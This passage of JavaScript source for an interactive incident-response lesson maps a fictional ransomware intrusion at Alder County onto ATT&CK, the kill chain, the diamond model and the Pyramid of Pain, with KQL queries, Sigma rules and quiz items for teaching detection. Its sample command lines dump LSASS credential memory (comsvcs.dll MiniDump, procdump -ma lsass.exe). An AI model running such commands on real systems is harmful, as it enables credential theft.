      'Syslog\n| where SyslogMessage has "%ASA-6-722051" and SyslogMessage has "<10.20.250.14>"\n| project TimeGenerated, SyslogMessage',
      'Syslog\n| where SyslogMessage has "%ASA-6-113039" and SyslogMessage has "User <jlee>"\n| project TimeGenerated, SyslogMessage',
    ];
    st({
      text: 'Investigators start at the ransom note and walk backward, each record naming the next account or address to look up: {back} back, the trail reaches **{where}**.',
      title: 'Walking the evidence backward (example)',
      state: { back: 3 },
      controls: [{ k: 'back', type: 'range', min: 0, max: 5, step: 1, label: 'Steps back', fmt: (v) => v + (v === 1 ? ' step' : ' steps') }],
      calc: (s) => ({ where: BACK[s.back].w }),
      cap: (s) => (s.back < 5 ? `Next question: ${BACK[s.back].sub}` : `End of the trail: ${BACK[s.back].sub}`),
      draw: (f, s) => Timeline(BACK, { upto: s.back, on: s.back, width: 460 }),
      art: { title: 'The query for this step (KQL)', lang: 'kql', body: (s) => BQ[s.back] },
    });

    q({
      q: 'An Event Viewer export in Pacific time shows a 4624 logon at 12/11/2026 06:21:07 PM. The VPN log shows the session started at 2026-12-12T02:04:51Z. Which came first?',
      choices: ['The 4624 logon, by about 8 hours', 'The VPN session, by about 16 minutes', 'They happened at the same moment'],
      a: 1,
      why: '06:21:07 PM Pacific Standard Time is 18:21:07 + 8 hours = 02:21:07 UTC on December 12, about 16 minutes after the VPN session started.',
      hints: ['That reading treats the local time as if it were UTC.', '', 'Convert 06:21 PM PST to UTC first.'],
    });

    // ============================================================ chapter 6 (detail)
    ch('Four frameworks applied to the same case', { detail: true });
    const TAC = [
      ['Reconnaissance', 'TA0043', 'gather information they can use to plan future operations', '—', 'nothing the county could see; the broker\'s work happened elsewhere'],
      ['Resource Development', 'TA0042', 'establish resources they can use to support operations', 'T1650', 'Acquire Access: the affiliate bought jlee\'s VPN login'],
      ['Initial Access', 'TA0001', 'get into your network', 'T1133, T1078.002', 'External Remote Services and Valid Accounts: Domain Accounts, the VPN login'],
      ['Execution', 'TA0002', 'run malicious code', 'T1569.002', 'Service Execution: PsExec\'s PSEXESVC service'],
      ['Persistence', 'TA0003', 'maintain their foothold', 'T1136.002', 'Create Account: Domain Account, the itadmin account'],
      ['Privilege Escalation', 'TA0004', 'gain higher-level permissions', 'T1078.002', 'Valid Accounts: Domain Accounts, using adm_rgarcia\'s stolen hash'],
      ['Stealth', 'TA0005', 'hide and conceal their actions, appearing as normal behavior', 'T1036.010', 'Masquerade Account Name: itadmin looks like a real IT account'],
      ['Defense Impairment', 'TA0112', 'break security mechanisms, pipelines, and tooling so defenders can\'t see or trust what\'s happening', 'T1685, T1685.005', 'Disable or Modify Tools (EDR removed) and Clear Windows Event Logs'],
      ['Credential Access', 'TA0006', 'steal account names and passwords', 'T1555.003, T1003.001, T1003.006', 'browser passwords on jlee\'s home PC, the LSASS dump and DCSync'],
      ['Discovery', 'TA0007', 'figure out your environment', 'T1018, T1482, T1069.002, T1135, T1046', 'nltest, net group, AdFind, net view and a network scanner'],
      ['Lateral Movement', 'TA0008', 'move through your environment', 'T1021.001, T1021.002, T1570', 'remote desktop, admin shares used by PsExec, copying tools between servers'],
      ['Collection', 'TA0009', 'gather data of interest to their goal', 'T1039', 'Data from Network Shared Drive: the HR and Finance shares'],
      ['Command and Control', 'TA0011', 'communicate with compromised systems to control them', 'T1219.002', 'Remote Desktop Software: AnyDesk'],
      ['Exfiltration', 'TA0010', 'steal data', 'T1567.002', 'Exfiltration to Cloud Storage: rclone to MEGA'],
      ['Impact', 'TA0040', 'manipulate, interrupt, or destroy your systems and data', 'T1490, T1489, T1486', 'backups and shadow copies deleted, SQL Server stopped, files encrypted'],
    ];
    st({
      text: '[[attack]] version 20 sorts attacker behavior into 15 tactics, the attacker\'s goals, and gives each technique an ID, so `T1003.006` names DCSync exactly in a report, a detection rule or an advisory[^attackv].',
      title: 'The Alder case on ATT&CK v20; click a tactic',
      state: { tac: 7 },
      calc: (s) => ({ tName: TAC[s.tac][0], tId: TAC[s.tac][1], tGoal: TAC[s.tac][2], tCase: TAC[s.tac][4] }),
      cap: '**{tName}** ({tId}): the adversary is trying to {tGoal}. In this case: {tCase}.',
      draw: (f, s) => Table([['Tactic', 'Techniques in this case'], ...TAC.map((r, i) => [{ s: r[0], set: ['tac', i] }, { s: r[3], mono: true, set: ['tac', i] }])], { colW: [176, 280], size: 12, hi: { [s.tac + 1]: 'acc' } }),
      note: 'The 2026 versions split the old Defense Evasion tactic into Stealth (TA0005, reusing the old ID) and Defense Impairment (TA0112), and moved some techniques to new IDs: Disable or Modify Tools, formerly T1562.001, is now T1685. Advisories written before April 2026 use the old IDs[^attackupd].',
    });

    const KC = [
      ['Reconnaissance', 'The broker picks Alder County from a pile of stolen logins.', 'watch leak and infostealer feeds for county accounts', 'keep staff from saving work passwords in home browsers'],
      ['Weaponization', 'Nothing to build: the attacker uses a working password instead of a weapon.', '—', '—'],
      ['Delivery', 'The VPN login as jlee from 203.0.113.77.', 'the new-address VPN query', 'MFA on the VPN'],
      ['Exploitation', 'None here: the VPN accepted a valid password. In a gateway attack, the exploit happens at this link.', 'alerts from the gateway vendor and threat feeds', 'patch the gateway'],
      ['Installation', 'The itadmin account and AnyDesk on FS01.', 'alarms on 4720, 4728 and new services (7045)', 'allow only approved remote access tools'],
      ['Command and control', 'Remote desktop over the VPN, then AnyDesk through the internet.', 'AnyDesk traffic from a server', 'block remote access tools at the firewall'],
      ['Actions on objectives', '380 GiB copied out, backups deleted, servers encrypted.', 'the upload alarm', 'backups on a network the domain cannot reach'],
    ];
    st({
      text: 'The [[killchain]] reads the same case as seven links that defenders try to break; it fits a password-based intrusion less well than a malware attack, because two links, weaponization and exploitation, barely happen here[^lmkc].',
      title: 'Click a link of the chain',
      state: { kc: 2 },
      calc: (s) => ({ kcName: KC[s.kc][0], kcCase: KC[s.kc][1] }),
      cap: '**{kcName}**: {kcCase}',
      draw: (f, s) => Stages(KC.map((k, i) => ({ s: k[0], set: ['kc', i] })), { on: s.kc, bw: 102, perRow: 4 }),
      art: { title: 'Courses of action for this link (the paper lists detect, deny, disrupt, degrade, deceive, destroy)', lang: 'text', body: (s) => `Phase:  ${KC[s.kc][0]}\nDetect: ${KC[s.kc][2]}\nDeny:   ${KC[s.kc][3]}` },
    });

    const DIA = {
      adv: { n: 'Adversary', sub: 'unknown affiliate', t: 'not known by name: an affiliate who bought access from a broker. Pivot: compare the tools and the order of steps with published advisories, such as CISA\'s on Akira[^akira].', q: '// No query finds a name. Compare the techniques with advisories:\n// T1133, T1003.001, T1003.006, T1136.002, T1219.002, T1567.002, T1490, T1486' },
      cap: { n: 'Capability', sub: 'MiniDump, DCSync, rclone', t: 'comsvcs.dll MiniDump, DCSync with Impacket, PsExec, AnyDesk, rclone and the encryptor. Pivot: search every machine for the same command lines.', q: 'DeviceProcessEvents\n| where ProcessCommandLine has_all ("comsvcs", "MiniDump") or FileName =~ "rclone.exe"\n| project Timestamp, DeviceName, AccountName, ProcessCommandLine' },
      infra: { n: 'Infrastructure', sub: '203.0.113.77, MEGA', t: 'the rented server 203.0.113.77, the MEGA account and the .onion chat site. Pivot: search all VPN logs for other accounts that logged in from 203.0.113.77.', q: 'Syslog\n| where SyslogMessage has "%ASA-6-113039" and SyslogMessage has "IP <203.0.113.77>"\n| parse SyslogMessage with * "User <" User ">" *\n| summarize first_seen = min(TimeGenerated) by User' },
      vic: { n: 'Victim', sub: 'jlee, DC01, FS01 …', t: 'Alder County: jlee\'s account, PKS-WS-114, DC01, FS01, BK01 and 40 servers. Pivot: list every machine each stolen account signed in to.', q: 'SecurityEvent\n| where EventID == 4624\n| where TargetUserName in ("jlee", "adm_rgarcia", "itadmin")\n| summarize logons = count() by TargetUserName, Computer, LogonType' },
    };
    st({
      text: 'The [[diamond]] describes each event by four connected parts, so one known part becomes a search for the others: the attacker\'s address 203.0.113.77 leads to every account that logged in from it[^diamond].',
      title: 'The Alder case as a diamond; click a corner',
      state: { v: 'infra' },
      calc: (s) => ({ vName: DIA[s.v].n, vText: DIA[s.v].t }),
      cap: '**{vName}**: {vText}',
      draw: (f, s) => {
        const W = 440, Hh = 286, bw = 150;
        const P = { adv: [W / 2, 26], infra: [bw / 2 + 2, Hh / 2], cap: [W - bw / 2 - 2, Hh / 2], vic: [W / 2, Hh - 26] };
        return Raw(W, Hh, (x, y) => {
          const L = (a, b, dash) => `<path d="M${x + P[a][0]} ${y + P[a][1]} L${x + P[b][0]} ${y + P[b][1]}" class="ln"${dash ? ' stroke-dasharray="5 4" style="opacity:.6"' : ''}/>`;
          let o = L('adv', 'infra') + L('adv', 'cap') + L('infra', 'vic') + L('cap', 'vic') + L('adv', 'vic', 1) + L('infra', 'cap', 1);
          o += `<text x="${x + W / 2 + 6}" y="${y + Hh / 2 - 34}" font-size="11" class="dim halo">social-political</text><text x="${x + W / 2}" y="${y + Hh / 2 + 16}" text-anchor="middle" font-size="11" class="dim halo">technology</text>`;
          for (const [k, d] of Object.entries(DIA)) { const b = Box(d.n, { w: bw, sub: d.sub, cls: s.v === k ? 'acc' : '', set: ['v', k], size: 13 }); o += b.d(x + P[k][0] - bw / 2, y + P[k][1] - b.h / 2); }
          return o;
        });
      },
      art: { title: 'The pivot from this corner (KQL)', lang: 'kql', body: (s) => DIA[s.v].q },
    });

    const PYR = [
      ['TTPs', 'tough', 'dumping LSASS, DCSync, copying shares to cloud storage. To evade, the attacker must change how they work.'],
      ['Tools', 'challenging', 'rclone, AnyDesk, PsExec, Mimikatz. The attacker must find and learn other tools.'],
      ['Network/host artifacts', 'annoying', 'the PSEXESVC service, C:\\ProgramData\\rc.conf, AnyDesk\'s install command. The attacker must change settings and habits.'],
      ['Domain names', 'simple', 'the .onion chat address in the note. A new one costs the attacker little.'],
      ['IP addresses', 'easy', '203.0.113.77. A new rented server takes minutes.'],
      ['Hash values', 'trivial', 'the SHA-256 of svc64.exe. Rebuilding the file changes it.'],
    ];
    st({
      text: 'The [[pyramid]] ranks indicators by how much it hurts the attacker when defenders detect them: a new [[ipaddr|IP address]] is easy to get, while a new way to steal passwords is tough to invent[^pyramid].',
      title: 'Indicators from the Alder case; click a level',
      state: { lvl: 0 },
      calc: (s) => ({ pName: PYR[s.lvl][0], pPain: PYR[s.lvl][1], pCase: PYR[s.lvl][2] }),
      cap: '**{pName}** (pain to the attacker: {pPain}). In this case: {pCase}',
      draw: (f, s) => {
        const W = 440, bh = 38, g = 4, top = 110, step = (W - top) / PYR.length;
        return Raw(W, PYR.length * (bh + g), (x, y) => PYR.map((p, j) => {
          const w1 = top + j * step, w2 = top + (j + 1) * step, yy = y + j * (bh + g), cx = x + W / 2, on = s.lvl === j;
          return `<g class="clk" data-set="lvl" data-v="${j}"><polygon points="${cx - w1 / 2},${yy} ${cx + w1 / 2},${yy} ${cx + w2 / 2},${yy + bh} ${cx - w2 / 2},${yy + bh}" class="bx ${on ? 'acc' : ''}"/><text x="${cx}" y="${yy + 16}" text-anchor="middle" font-size="12.5" class="bold ${on ? 'accT' : ''}">${esc(p[0])}</text><text x="${cx}" y="${yy + 31}" text-anchor="middle" font-size="11" class="${on ? 'accT' : 'dim'}">${esc(p[1])}</text></g>`;
        }).join(''));
      },
      art: {
        title: 'A Sigma rule at the top of the pyramid: it matches the behavior, not one file',
        lang: 'sigma',
        body: String.raw`title: LSASS memory dumped with comsvcs.dll
status: experimental
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    CommandLine|contains|all:
      - 'comsvcs'
      - 'MiniDump'
  condition: selection
tags:
  - attack.credential-access
  - attack.t1003.001
level: high`,
      },
    });

    const SIG = [
      ['rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Windows\\Temp\\x.dmp full', 'C:\\Windows\\System32\\rundll32.exe', true],
      ['C:\\Users\\Public\\r.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 x.dmp full', 'C:\\Users\\Public\\r.exe', true],
      ['procdump64.exe -accepteula -ma lsass.exe x.dmp', 'C:\\Tools\\procdump64.exe', true],
      ['findstr /s /i "comsvcs MiniDump" C:\\Scripts\\*.ps1', 'C:\\Windows\\System32\\findstr.exe', false],
    ];
    const sigHit = (s, r) => /comsvcs/i.test(r[0]) && /minidump/i.test(r[0]) && (!s.img || /\\rundll32\.exe$/i.test(r[1]));
    st({
      text: 'A rule written for a behavior still has gaps: requiring the program name rundll32.exe removes a false alarm but misses a renamed copy, and neither version sees a different dumping tool.',
      title: 'Test the rule on four command lines',
      state: { img: false },
      controls: [{ k: 'img', type: 'toggle', label: 'Also require rundll32.exe as the program' }],
      calc: (s) => { const fp = SIG.filter((r) => !r[2] && sigHit(s, r)).length; return { caught: SIG.filter((r) => r[2] && sigHit(s, r)).length, fps: fp === 1 ? '1 false alarm' : fp + ' false alarms' }; },
      cap: 'Caught {caught} of 3 real dumps, with {fps}. Catching all three needs a rule on the act itself, a process opening LSASS memory, which Sysmon (event 10) and EDR record.',
      draw: (f, s) => Table([['Command line', 'Real dump?', 'Rule'], ...SIG.map((r) => [{ s: r[0], mono: true }, r[2] ? 'yes' : 'no (admin script)', sigHit(s, r) ? 'match' : '—'])], { colW: [270, 96, 60], size: 11.5, hi: Object.fromEntries(SIG.map((r, i) => [i + 1, sigHit(s, r) ? (r[2] ? 'blu' : 'acc') : (r[2] ? 'acc' : '')])) }),
      art: {
        title: 'The rule being tested (Sigma)',
        lang: 'sigma',
        body: (s) => `detection:
  selection:
    CommandLine|contains|all:
      - 'comsvcs'
      - 'MiniDump'${s.img ? "\n    Image|endswith: '\\rundll32.exe'" : ''}
  condition: selection`,
        hl: (s) => (s.img ? [5] : []),
      },
    });

    q({
      q: 'Your manager asks for a blocklist of the attacker\'s IP addresses and file hashes from the Alder case, to share with other counties. Why is that not enough, and what would you send as well?',
      a: 'The addresses and hashes sit at the bottom of the Pyramid of Pain: the attacker rents a new server and rebuilds the encryptor in minutes, so the list will be stale before most counties load it. Send the behavior as well: VPN logins without MFA from addresses a user never had, LSASS dumps through comsvcs.dll, replication requests from accounts that are not domain controllers, new members of Domain Admins, PSEXESVC and AnyDesk installs on servers, and rclone uploads to cloud storage, with the ATT&CK IDs and ready-to-run queries (KQL or Sigma).',
      why: 'IOCs still help to find this exact attacker quickly; TTP detections also catch the next attacker who works the same way.',
    });
  },
});
